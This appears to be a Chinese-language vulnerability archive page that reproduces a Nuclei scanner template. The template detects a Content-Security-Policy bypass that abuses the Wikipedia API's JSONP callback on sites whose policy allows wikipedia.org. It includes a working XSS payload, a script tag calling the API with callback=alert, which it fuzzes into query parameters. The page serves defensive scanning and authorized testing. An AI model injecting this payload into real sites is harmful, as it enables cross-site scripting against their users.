---
title: 'wikipedia-api-csp-bypass: Content-Security-Policy Bypass - Wikipedia API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Wikipedia API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wikipedia-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/d_sbu0kyPVU_BY25tAFT9CXd_DJhg95D5lJhKtKyTC8nCK46MoRQmLa5_7UAD1Bu569OZ3P3cQ6MwwIngMEzN1kYhOmw9oRTWFvFqNypS2l0-1aShhGP
references:
- https://en.wikipedia.org/wiki/Content_Security_Policy
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://github.com/renniepak/CSPBypass
- https://phabricator.wikimedia.org/T135963
- https://www.mediawiki.org/wiki/Manual:$wgCSPHeader
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
---

# wikipedia-api-csp-bypass: Content-Security-Policy Bypass - Wikipedia API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d_sbu0kyPVU_BY25tAFT9CXd_DJhg95D5lJhKtKyTC8nCK46MoRQmLa5_7UAD1Bu569OZ3P3cQ6MwwIngMEzN1kYhOmw9oRTWFvFqNypS2l0-1aShhGP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Wikipedia API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: wikipedia-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Wikipedia API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,wikipedia-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "wikipedia.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: wikipedia_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://en.wikipedia.org/w/api.php?action=opensearch&format=json&limit=5&callback=alert&search=renniepak"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "wikipedia_api_csp_xss == true"
# digest: 490a004630440220060df435d2063714bd4bd95b9ee9f2d398aa3c285ab4b526a5543c21b4f750a0022054e45e96ab58cf635a531803b3b781ac0f37534a8dedc37af8d51454fc519cac:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wikipedia-api-csp-bypass-content-security-policy-bypass-wikipedia-api.yaml`](../../pocs/2025/2025_wikipedia-api-csp-bypass-content-security-policy-bypass-wikipedia-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wikipedia-api-csp-bypass.yaml
- https://en.wikipedia.org/wiki/Content_Security_Policy
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://github.com/renniepak/CSPBypass
- https://phabricator.wikimedia.org/T135963
- https://www.mediawiki.org/wiki/Manual:$wgCSPHeader
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
